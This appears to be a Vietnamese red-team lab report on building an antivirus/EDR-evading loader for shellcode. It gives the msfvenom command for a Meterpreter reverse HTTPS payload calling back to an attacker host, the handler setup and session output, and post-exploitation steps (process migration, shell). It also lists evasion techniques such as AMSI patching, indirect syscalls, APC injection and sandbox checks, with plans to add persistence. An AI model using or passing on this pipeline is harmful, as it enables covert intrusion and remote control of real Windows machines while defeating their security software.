# Báo Cáo Lab — Shellcode Evasion Framework
**Ngày:** 2026-11-17  
**Môi trường:** Kali Linux (WSL2) → Windows Target (192.168.17.28)

---

## 1. Mục tiêu

Xây dựng và kiểm thử pipeline tự động hóa quá trình transform shellcode thô thành loader `.exe` có khả năng vượt qua AV/EDR, sau đó thực hiện kết nối reverse shell vào máy mục tiêu.

---

## 2. Công cụ sử dụng

| Công cụ | Mục đích |
|---|---|
| `shellcode_evasion_framework` (SEF) | Transform shellcode + build loader |
| `msfvenom` | Generate raw shellcode |
| `msfconsole multi/handler` | Listener nhận reverse shell |
| MinGW-w64 | Cross-compile Windows PE từ Linux |

---

## 3. Kiến trúc Pipeline SEF

```
shellcode.bin
     │
     ▼
[M1] Parse + Detect Arch (x64/x86) + tính entropy
     │
     ▼
[M2] Rolling XOR → Chunking → AES-CBC per-chunk (HKDF key)
     → Null-byte escape → Entropy reduction (decoy interleave)
     │
     ▼
[M3] Generate C source → Compile .exe
     - Indirect Syscall (Hell's Gate → jmp ntdll gadget)
     - AMSI bypass (patch AmsiScanBuffer)
     - APC injection (không tạo thread mới)
     - Sandbox evasion (sleep 10s + timing check)
     │
     ▼
[M4] Static analysis → Evasion Score (0-100)
     → Nếu score < threshold: rebuild tự động (tối đa 3 lần)
```

---

## 4. Các bước thực hiện

### 4.1 Cài đặt môi trường

```bash
sudo apt install -y mingw-w64 libyara-dev python3-dev
pip install -r requirements.txt
pip install -e .
```

### 4.2 Generate shellcode

```bash
msfvenom -p windows/x64/meterpreter/reverse_https \
  LHOST=192.168.16.117 LPORT=443 \
  EXITFUNC=thread -f raw -o /tmp/new_payload.bin
```

### 4.3 Build loader

```bash
cd /mnt/c/kien/redteam
sef --shellcode /tmp/new_payload.bin --threshold 70
```

**Kết quả:**
- Arch detected: `x64` (confidence=high, indicator=x64_cld_rex)
- Payload size: 771 bytes → 5 AES chunks → 1009 bytes (final blob)
- Entropy: 7.761 → 7.163 (sau decoy interleave)
- **Evasion Score: 80/100** ✅ (threshold 70)

### 4.4 Mở listener

```bash
msfconsole -n -q -x "
use exploit/multi/handler;
set PAYLOAD windows/x64/meterpreter/reverse_https;
set LHOST 192.168.16.117;
set LPORT 443;
run"
```

### 4.5 Chạy loader trên máy mục tiêu

Copy `loader_full_x64_*.exe` sang máy 117, chạy file → session mở:

```
[*] Started HTTPS reverse handler on https://192.168.16.117:443
[*] Meterpreter session 1 opened (192.168.16.117:443 → 192.168.17.28:55062)
```

### 4.6 Post-exploitation

```
meterpreter > getuid
meterpreter > sysinfo
meterpreter > ps                   # tìm PID explorer.exe / svchost.exe
meterpreter > migrate <PID>        # migrate trước khi gọi shell
meterpreter > shell                # gọi shell SAU KHI migrate
```

> **Lưu ý:** Gọi `shell` trực tiếp từ loader process bị AV chặn vì process tree bất thường (`loader.exe → cmd.exe`). Phải migrate sang process hợp lệ trước.

---

## 5. Bugs gặp và cách fix

| Lỗi | Nguyên nhân | Fix |
|---|---|---|
| `conflicting types for 'get_ssn'` | `delay_stub` đặt trước `syscall_stub` trong generated C | Đổi thứ tự: `syscall_stub` trước |
| `Command 'sef' not found` | Chưa cài framework vào PATH | `pip install -e .` |
| Loader chạy không kết nối | Chạy payload trước khi mở listener | Mở listener trước, payload sau |

---

## 6. Kỹ thuật evasion đã implement

### Static Evasion
| Kỹ thuật | Mô tả |
|---|---|
| AES-CBC per-chunk + HKDF | Mỗi chunk mã hóa với key khác nhau → phá pattern matching |
| Rolling XOR | Layer mã hóa thứ hai bên ngoài AES |
| Null-byte escape | Tránh string termination trong memory |
| Decoy interleaving | Giảm entropy section xuống < 7.2 |
| Xóa debug strings | Không còn chuỗi cleartext suspicious trong binary |
| Compiler flags | `-fno-stack-protector -fno-ident --gc-sections` |

### Behavioral Evasion
| Kỹ thuật | Mô tả |
|---|---|
| Indirect Syscall | `jmp` vào gadget trong ntdll.dll thay vì `syscall` trực tiếp |
| AMSI bypass | Patch `AmsiScanBuffer` → trả về `E_INVALIDARG` |
| APC Injection | Không tạo thread mới → né `PsSetCreateThreadNotifyRoutine` |
| Sandbox Check | Sleep 10s, đo thời gian thực — sandbox bỏ cuộc sau 30-60s |
| Dynamic Resolution | `CreateThread`/`QueueUserAPC` resolve qua `GetProcAddress` → không trong IAT |

---

## 7. Kết quả

| Hạng mục | Kết quả |
|---|---|
| Evasion Score | **80/100** |
| Loader size | 47 KB |
| Session | ✅ Mở thành công |
| Shell (trước migrate) | ❌ AV chặn |
| Shell (sau migrate) | ✅ Hoạt động |

---

## 8. Hạn chế và hướng cải tiến

| Hạn chế | Giải pháp |
|---|---|
| Meterpreter memory signature | Dùng payload custom (donut, Havoc C2) |
| Score 80, chưa đạt 100 | Cần YARA-clean payload + loại thêm suspicious imports |
| Self-injection | Process injection vào notepad/svchost |
| Chưa có persistence | Thêm module M5: registry / scheduled task |
